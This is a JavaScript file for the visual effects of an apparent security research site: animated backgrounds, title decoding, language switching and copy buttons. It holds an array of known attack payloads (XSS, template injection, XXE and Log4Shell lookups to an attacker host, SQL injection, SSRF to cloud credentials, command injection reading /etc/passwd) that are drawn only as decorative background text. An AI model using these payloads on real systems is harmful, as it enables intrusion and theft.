/* Runs on every research page: binary rain, title decodes from 0/1, code highlighting, copy buttons */
(() => {
  const reduce = matchMedia('(prefers-reduced-motion: reduce)');
  const rnd01 = () => (Math.random() < 0.5 ? '0' : '1');

  function decode(el, speed = 20) {
    const target = el.textContent.replace(/\s+/g, ' ').trim();
    if (!target || reduce.matches) return;
    const chars = Array.from(target); let f = 0;
    const tick = () => {
      el.textContent = chars.map((c, i) => c === ' ' ? ' ' : (i < f - 10 ? c : rnd01())).join('');
      if (++f <= chars.length + 10) setTimeout(tick, speed); else el.textContent = target;
    };
    tick();
  }

  // prepares the page (runs automatically; view.html calls it after loading the Markdown)
  window.ResearchPage = function prepare() {
    setupLang();
    { const bg = (document.querySelector('meta[name="bg"]')?.content || '').toLowerCase();
      if (/^(on|true|yes)$/i.test(document.querySelector('meta[name="rain"]')?.content || '')) startRain();
      else if (!bg || bg === 'scan') startScan();      // default: same as the homepage, but slower and fainter
      else staticRain(); }
    const h1 = document.querySelector('.post-head h1'); if (h1) decode(h1);
    // date from the <meta name="date"> tag
    const meta = n => document.querySelector(`meta[name="${n}"]`)?.content || '';
    const dateEl = document.querySelector('[data-date]'), readEl = document.querySelector('[data-read]');
    if (dateEl && !dateEl.textContent) dateEl.textContent = meta('date');
    const prose = document.querySelector('.prose');
    if (readEl && prose) readEl.textContent = Math.max(1, Math.round(prose.innerText.split(/\s+/).length / 200)) + ' min read';
    // cover image — cover: img/name.png  (Markdown) or <meta name="cover" content="img/name.png"> (HTML)
    const cover = meta('cover');
    const art = document.querySelector('article');
    if (cover && art && !document.querySelector('.cover')) {
      const fig = document.createElement('figure'); fig.className = 'cover';
      if (/^photo$/i.test(meta('cover-style')) || !window.binaryImage) {
        const img = document.createElement('img'); img.src = cover; img.alt = ''; img.decoding = 'async';
        img.onerror = () => fig.remove(); fig.appendChild(img);
        if (/^full$/i.test(meta('cover-fit'))) fig.classList.add('full');   // show the whole picture, nothing cut off
      } else {
        const cv = document.createElement('canvas'); cv.setAttribute('aria-hidden', 'true');
        fig.appendChild(cv); art.prepend(fig);
        window.binaryImage(cv, cover, { cell: 7, palette: /^(bwr|white-red)$/i.test(meta('cover-colors')) ? 'bwr' : '', position: meta('cover-position'), fit: meta('cover-fit'), chars: meta('cover-chars') });
      }
      if (!fig.isConnected) art.prepend(fig);
      buildOverlay(fig);
    }
    // side code columns — on when the post has  sides: on  (Markdown) or <meta name="sides" content="on"> (HTML)
    if (/^(on|true|yes)$/i.test(meta('sides'))) buildSides();
    // code highlighting
    if (window.hljs) document.querySelectorAll('.prose pre code').forEach(c => { try { hljs.highlightElement(c); } catch {} });
    // copy button
    document.querySelectorAll('.prose pre').forEach(pre => {
      if (pre.parentElement.classList.contains('codebox')) return;
      const box = document.createElement('div'); box.className = 'codebox';
      pre.replaceWith(box); box.appendChild(pre);
      const b = document.createElement('button'); b.className = 'copy'; b.type = 'button'; b.textContent = 'copy';
      b.onclick = async () => {
        try { await navigator.clipboard.writeText(pre.innerText); b.textContent = 'copied'; } catch { b.textContent = 'error'; }
        setTimeout(() => (b.textContent = 'copy'), 1400);
      };
      box.appendChild(b);
    });
  };
  // EN | AR switch — shows only when the post has both languages
  function setupLang() {
    const blocks = [...document.querySelectorAll('.prose [data-lang]')];
    const h1 = document.querySelector('.post-head h1');
    const metaAr = document.querySelector('meta[name="title-ar"]')?.content;
    if (h1 && metaAr && !h1.dataset.titleAr) { h1.dataset.titleAr = metaAr; h1.dataset.titleEn = h1.textContent.trim(); }
    const langs = new Set(blocks.map(b => b.dataset.lang));
    if (!(langs.has('en') && langs.has('ar'))) return;
    const KEY = 'research-lang';
    const saved = (() => { try { return localStorage.getItem(KEY); } catch { return null; } })();
    const fromUrl = new URLSearchParams(location.search).get('lang');
    let lang = ['en', 'ar'].includes(fromUrl) ? fromUrl : (saved === 'ar' ? 'ar' : 'en');   // English by default
    const sw = document.createElement('div'); sw.className = 'lang-switch'; sw.setAttribute('role', 'group'); sw.setAttribute('aria-label', 'Language');
    const btns = ['en', 'ar'].map(l => {
      const b = document.createElement('button'); b.type = 'button'; b.textContent = l.toUpperCase(); b.lang = l;
      b.onclick = () => { apply(l, true); try { localStorage.setItem(KEY, l); } catch {} };
      sw.appendChild(b); return b;
    });
    const bar = document.querySelector('.topbar');
    if (bar) bar.insertBefore(sw, bar.lastElementChild);
    function apply(l, animate) {
      lang = l;
      blocks.forEach(b => (b.hidden = b.dataset.lang !== l));
      btns.forEach(b => b.setAttribute('aria-pressed', String(b.lang === l)));
      document.querySelector('.post-head')?.setAttribute('dir', l === 'ar' ? 'rtl' : 'ltr');
      if (h1 && h1.dataset.titleAr) {
        const tt = l === 'ar' ? h1.dataset.titleAr : h1.dataset.titleEn;
        h1.textContent = tt; document.title = tt;
        if (animate) decode(h1, 15);
      }
      const prose = document.querySelector('.prose'), readEl = document.querySelector('[data-read]');
      if (prose && readEl) readEl.textContent = Math.max(1, Math.round(prose.innerText.split(/\s+/).length / 200)) + ' min read';
    }
    apply(lang, false);
  }

  // words written over the cover:  cover-title, cover-left, cover-right  (lines split with |, lines starting with // are red)
  function buildOverlay(fig) {
    const meta = n => document.querySelector(`meta[name="${n}"]`)?.content || '';
    const title = meta('cover-title'), left = meta('cover-left'), right = meta('cover-right');
    if (!title && !left && !right) return;
    const ov = document.createElement('div'); ov.className = 'cover-ov'; ov.setAttribute('aria-hidden', 'true');
    const lines = [];
    const add = (box, text) => text.split('|').map(s => s.trim()).filter(Boolean).forEach(s => {
      const d = document.createElement('div'); d.textContent = s;
      if (s.startsWith('//')) d.className = 'h';
      box.appendChild(d); lines.push(d);
    });
    if (title) { const t = document.createElement('div'); t.className = 'cv-title'; add(t, title); ov.appendChild(t); }
    const l = document.createElement('div'); l.className = 'cv-left'; add(l, left); ov.appendChild(l);
    const r = document.createElement('div'); r.className = 'cv-right'; add(r, right); ov.appendChild(r);
    fig.appendChild(ov);
    // each line decodes from 0/1, then a random line re-scrambles every couple of seconds
    lines.forEach((d, i) => setTimeout(() => decode(d, 18), 300 + i * 120));
    if (!reduce.matches) setInterval(() => { if (!document.hidden) decode(lines[(Math.random() * lines.length) | 0], 22); }, 1800);
  }

  // text for the side columns: a ```side block if the post has one, otherwise the post's code blocks
  function buildSides() {
    if (document.querySelector('.side')) return;
    let src = '';
    const custom = document.querySelector('.prose pre code.language-side, #side-code');
    if (custom) { src = custom.textContent; (custom.closest('pre') || custom).remove(); }
    else src = [...document.querySelectorAll('.prose pre code')].map(c => c.textContent).join('\n\n');
    if (!src.trim()) src = document.querySelector('.prose')?.innerText || '';
    src = src.trim(); if (!src) return;
    while (src.length < 2500) src += '\n\n' + src;          // long enough to fill the screen
    const esc = s => s.replace(/&/g, '&amp;').replace(/</g, '&lt;').replace(/>/g, '&gt;');
    // red for links and for attribute values ( ="..."  or  =\"...\" ), white for the rest (JSON keys stay white)
    const html = esc(src)
      .replace(/https?:\/\/[^\s"'\\]+/g, m => `\u0000${m}\u0001`)
      .replace(/=(\\?")([^"\\\u0000]*)(\\?")/g, (m, a, v, b) => `=${a}\u0000${v}\u0001${b}`)
      .replace(/\u0000/g, '<span class="r">').replace(/\u0001/g, '</span>');
    document.body.classList.add('sides');
    ['side-left', 'side-right'].forEach((cls, i) => {
      const box = document.createElement('div'); box.className = 'side ' + cls; box.setAttribute('aria-hidden', 'true');
      const pre = document.createElement('pre');
      pre.innerHTML = html + '\n\n' + html;                   // doubled for a seamless loop
      pre.style.setProperty('--dur', Math.round(src.length / 25) + (i ? 15 : 0) + 's');
      box.appendChild(pre); document.body.appendChild(box);
    });
  }

  if (!document.body.dataset.manual) addEventListener('DOMContentLoaded', () => window.ResearchPage());

  // gentle scan background (default on research pages): rows of bytes drifting up very slowly,
  // and a darker middle so the text stays easy to read
  const PAYLOADS = [
    "jaVasCript:/*-/*`/*\\`/*'/*\"/**/(/* */oNcliCk=alert() )//%0D%0A%0d%0a//</stYle/</titLe/</teXtarEa/</scRipt/--!>\\x3csVg/<sVg/oNloAd=alert()//>\\x3e",
    "{{''.__class__.__mro__[1].__subclasses__()[407]('id',shell=True,stdout=-1).communicate()}}",
    "{\"$type\":\"System.Windows.Data.ObjectDataProvider, PresentationFramework\",\"MethodName\":\"Start\",\"MethodParameters\":{\"$type\":\"System.Collections.ArrayList\",\"$values\":[\"cmd\",\"/c calc\"]}}",
    "<?xml version=\"1.0\"?><!DOCTYPE r [<!ENTITY % x SYSTEM \"http://attacker/evil.dtd\"> %x;]><r>&exfil;</r>",
    "' UNION SELECT NULL,table_name,NULL FROM information_schema.tables-- -",
    "${jndi:ldap://${sys:java.version}.attacker/a}",
    "rO0ABXNyABdqYXZhLnV0aWwuUHJpb3JpdHlRdWV1ZZTaMLT7P4KxAwACSQAEc2l6ZUwACmNvbXBhcmF0b3J0",
    "AAEAAAD/////AQAAAAAAAAAMAgAAAF5NaWNyb3NvZnQuUG93ZXJTaGVsbC5FZGl0b3I=",
    "{\"__proto__\":{\"shell\":\"node\",\"NODE_OPTIONS\":\"--require /proc/self/environ\"}}",
    "http://169.254.169.254/latest/meta-data/iam/security-credentials/",
    "gopher://127.0.0.1:6379/_%2A1%0D%0A%248%0D%0Aflushall%0D%0A",
    "'||(SELECT CASE WHEN (1=1) THEN pg_sleep(5) ELSE pg_sleep(0) END)--",
    "../../../../../../proc/self/environ%00.png",
    "\"><svg/onload=eval(atob`YWxlcnQoZG9jdW1lbnQuZG9tYWluKQ==`)>",
    "O:8:\"Monolog\\Handler\\SyslogUdpHandler\":1:{s:9:\"\\0*\\0socket\";O:29:\"Monolog\\Handler\\BufferHandler\"",
    "%0d%0aContent-Length:%200%0d%0a%0d%0aHTTP/1.1%20200%20OK%0d%0a",
    "{{#with \"s\" as |string|}}{{#with \"e\"}}{{#with split as |conslist|}}{{this.pop}}",
    "<!--#exec cmd=\"/bin/bash -c 'id'\"-->",
    ";${IFS}cat${IFS}/etc/passwd${IFS}#",
    "<iframe srcdoc=\"<script>parent.postMessage(document.cookie,'*')</script>\">"
  ];

  // quiet frame: the background fades out before the boxes, so nothing moves right next to them
  function quietFrame(ctx, R, f, H) {
    if (!R || !R.width) return;
    const bg = 'rgba(10,10,10,1)', no = 'rgba(10,10,10,0)';
    let g = ctx.createLinearGradient(R.left - f, 0, R.left, 0); g.addColorStop(0, no); g.addColorStop(1, bg);
    ctx.fillStyle = g; ctx.fillRect(R.left - f, 0, f, H);
    g = ctx.createLinearGradient(R.right, 0, R.right + f, 0); g.addColorStop(0, bg); g.addColorStop(1, no);
    ctx.fillStyle = g; ctx.fillRect(R.right, 0, f, H);
    ctx.fillStyle = bg; ctx.fillRect(R.left, 0, R.right - R.left, H);
  }

  function startScan() {
    const c = document.getElementById('bin'); if (!c || c.dataset.on) return; c.dataset.on = 'scan';
    const ctx = c.getContext('2d'), LH = 18;
    const pick = () => PAYLOADS[(Math.random() * PAYLOADS.length) | 0];
    let rows = [], off = 0, W = 0, H = 0, dpr = 1;
    // each row is drawn once into a small image, then moved with drawImage so slow motion stays smooth
    function row() {
      const red = Math.random() < 0.12, text = pick() + '    ' + pick() + '    ' + pick();
      const m = document.createElement('canvas').getContext('2d');
      m.font = '11px monospace';
      const w = Math.min(Math.ceil(m.measureText(text).width) + 4, 3000), h = LH;
      m.canvas.width = w * dpr; m.canvas.height = h * dpr; m.scale(dpr, dpr);
      m.font = '11px monospace'; m.textBaseline = 'top';
      m.fillStyle = red ? 'rgba(255,60,60,0.28)' : 'rgba(200,200,200,0.2)';
      m.fillText(text, 0, 3);
      return { img: m.canvas, w, h, x: -Math.random() * 500 };
    }
    let shade = null;
    function draw() {
      ctx.clearRect(0, 0, W, H);
      rows.forEach((r, j) => ctx.drawImage(r.img, r.x, j * LH - off - 12, r.w, r.h));
      ctx.fillStyle = shade; ctx.fillRect(0, 0, W, H);
      quietFrame(ctx, document.querySelector('article')?.getBoundingClientRect(), 160, H);
    }
    function size() {
      dpr = Math.min(devicePixelRatio || 1, 2); W = innerWidth; H = innerHeight;
      c.width = W * dpr; c.height = H * dpr; ctx.setTransform(dpr, 0, 0, dpr, 0, 0);
      shade = ctx.createRadialGradient(W / 2, H / 2, Math.min(W, H) * 0.15, W / 2, H / 2, Math.max(W, H) * 0.6);
      shade.addColorStop(0, 'rgba(10,10,10,0.5)'); shade.addColorStop(1, 'rgba(10,10,10,0)');
      rows = Array.from({ length: Math.ceil(H / LH) + 2 }, row); draw();
    }
    let last = 0;
    function loop(now) {                                   // every screen frame, speed based on time
      const k = last ? Math.min(3, (now - last) / 33) : 1; last = now;
      if (!document.hidden) {
        off += 0.6 * k;
        if (off >= LH) { off -= LH; rows.shift(); rows.push(row()); }
        draw();
      }
      requestAnimationFrame(loop);
    }
    size(); addEventListener('resize', size);
    if (!reduce.matches) requestAnimationFrame(loop);
  }

  // still 0/1 background on research pages. Pick a style with  bg: <name>  at the top of a post:
  //   (default is the moving scan)  edges | rain | depth | stars | grid | dump  for a still background
  function staticRain() {
    const c = document.getElementById('bin');
    if (!c || c.dataset.on) return; c.dataset.on = 'static';
    const ctx = c.getContext('2d');
    const style = (document.querySelector('meta[name="bg"]')?.content || 'edges').toLowerCase();
    const R = () => Math.random();
    function shade(W, H, mid) {                               // darker behind the article, so text stays easy to read
      const g = ctx.createRadialGradient(W / 2, H / 2, Math.min(W, H) * 0.12, W / 2, H / 2, Math.max(W, H) * 0.6);
      g.addColorStop(0, `rgba(10,10,10,${mid})`); g.addColorStop(1, 'rgba(10,10,10,0)');
      ctx.fillStyle = g; ctx.fillRect(0, 0, W, H);
    }
    const STYLES = {
      // 1. frozen rain: columns of trails, brighter at the head
      rain(W, H) {
        const fs = 16; ctx.font = fs + 'px monospace';
        for (let i = 0; i < W / fs; i++) {
          let y = -Math.floor(R() * H / fs);
          while (y < H / fs) {
            const len = 4 + Math.floor(R() * 14);
            for (let k = 0; k < len; k++) {
              ctx.fillStyle = k === len - 1 && R() < 0.3 ? 'rgba(255,255,255,0.45)' : `rgba(150,150,150,${0.05 + 0.25 * k / len})`;
              ctx.fillText(rnd01(), i * fs, (y + k) * fs);
            }
            y += len + 4 + Math.floor(R() * H / fs * 0.6);
          }
        }
      },
      // 2. depth: three layers of rain at different sizes, sparse
      depth(W, H) {
        for (const L of [{ fs: 11, d: 0.55, a: 0.10, h: 0.22 }, { fs: 15, d: 0.35, a: 0.16, h: 0.38 }, { fs: 21, d: 0.16, a: 0.22, h: 0.6 }]) {
          ctx.font = L.fs + 'px monospace';
          for (let i = 0; i < W / L.fs; i++) {
            if (R() > L.d) continue;
            let y = -Math.floor(R() * H / L.fs * 0.5);
            while (y < H / L.fs) {
              const len = 3 + Math.floor(R() * 10);
              for (let k = 0; k < len; k++) {
                const head = k === len - 1;
                ctx.fillStyle = head ? `rgba(235,235,235,${L.h})` : `rgba(160,160,160,${L.a * (0.25 + 0.75 * k / len)})`;
                ctx.fillText(rnd01(), i * L.fs, (y + k + 1) * L.fs);
              }
              y += len + 6 + Math.floor(R() * H / L.fs * 0.9);
            }
          }
        }
        shade(W, H, 0.85);
      },
      // 3. stars: single digits scattered like a night sky, a few bright ones
      stars(W, H) {
        const n = Math.round(W * H / 2600);
        for (let i = 0; i < n; i++) {
          const big = R() < 0.06, fs = big ? 18 : 10 + Math.floor(R() * 5);
          ctx.font = fs + 'px monospace';
          ctx.fillStyle = big ? 'rgba(240,240,240,0.55)' : `rgba(160,160,160,${0.08 + R() * 0.22})`;
          ctx.fillText(rnd01(), R() * W, R() * H);
        }
        shade(W, H, 0.6);
      },
      // 4. grid: an even, very faint grid of digits with a soft wave of brighter ones
      grid(W, H) {
        const fs = 14, gx = 18, gy = 20; ctx.font = fs + 'px monospace';
        for (let y = gy; y < H; y += gy) for (let x = 0; x < W; x += gx) {
          const w = 0.5 + 0.5 * Math.sin(x / 140 + y / 90) * Math.cos(y / 160 - x / 300);
          ctx.fillStyle = `rgba(170,170,170,${0.03 + 0.17 * w * w})`;
          ctx.fillText(rnd01(), x, y);
        }
        shade(W, H, 0.7);
      },
      // 5. edges: digits only along the left and right sides, fading towards the middle
      edges(W, H) {
        const fs = 15; ctx.font = fs + 'px monospace';
        const band = Math.max(120, (W - 820) / 2);
        for (let x = 0; x < W; x += fs) {
          const d = Math.min(x, W - x);
          if (d > band) continue;
          const k = 1 - d / band;
          for (let y = fs; y < H; y += fs) {
            if (R() > 0.35 + 0.5 * k) continue;
            ctx.fillStyle = R() < 0.03 * k ? 'rgba(255,255,255,0.6)' : `rgba(160,160,160,${0.05 + 0.3 * k * k})`;
            ctx.fillText(rnd01(), x, y);
          }
        }
      },
      // 6. dump: rows of binary bytes like a memory dump, very faint, with offsets
      dump(W, H) {
        const fs = 13; ctx.font = fs + 'px monospace';
        const byte = () => Array.from({ length: 8 }, rnd01).join('');
        let addr = Math.floor(R() * 0xfffff) & ~0xf;
        for (let y = fs + 6; y < H; y += fs + 7) {
          ctx.fillStyle = 'rgba(120,120,120,0.16)'; ctx.fillText(addr.toString(16).padStart(8, '0'), 12, y);
          let x = 110;
          while (x < W - 60) {
            const hot = R() < 0.02;
            ctx.fillStyle = hot ? 'rgba(240,240,240,0.5)' : `rgba(160,160,160,${0.06 + R() * 0.1})`;
            const s = byte(); ctx.fillText(s, x, y); x += ctx.measureText(s + '  ').width;
          }
          addr += 16;
        }
        shade(W, H, 0.85);
      },
    };
    function draw() {
      const dpr = Math.min(devicePixelRatio || 1, 2), W = innerWidth, H = innerHeight;
      c.width = W * dpr; c.height = H * dpr; ctx.setTransform(dpr, 0, 0, dpr, 0, 0);
      ctx.clearRect(0, 0, W, H);
      (STYLES[style] || STYLES.edges)(W, H);
    }
    draw(); let to; addEventListener('resize', () => { clearTimeout(to); to = setTimeout(draw, 150); });
  }

  // binary rain: off on research pages, unless the post asks for it with  rain: on
  function startRain() {
    const c = document.getElementById('bin');
    if (!c || c.dataset.on) return; c.dataset.on = '1';
    const ctx = c.getContext('2d'); let cols, drops, fs = 16;
    function init() {
      c.width = innerWidth; c.height = innerHeight; cols = Math.floor(c.width / fs);
      drops = Array(cols).fill(0).map(() => Math.random() * c.height / fs);
      ctx.clearRect(0, 0, c.width, c.height);
    }
    function step() {
      if (!reduce.matches) {
        ctx.globalCompositeOperation = 'destination-out'; ctx.fillStyle = 'rgba(0,0,0,0.08)'; ctx.fillRect(0, 0, c.width, c.height);
        ctx.globalCompositeOperation = 'source-over'; ctx.font = fs + 'px monospace';
        for (let i = 0; i < cols; i++) {
          const y = drops[i] * fs;
          ctx.fillStyle = Math.random() < 0.08 ? '#ffffff' : '#4a4a4a'; ctx.fillText(rnd01(), i * fs, y);
          if (y > c.height && Math.random() > 0.975) drops[i] = 0;
          drops[i] += 0.5;
        }
      }
      requestAnimationFrame(step);
    }
    init(); addEventListener('resize', init); requestAnimationFrame(step);
  }
})();
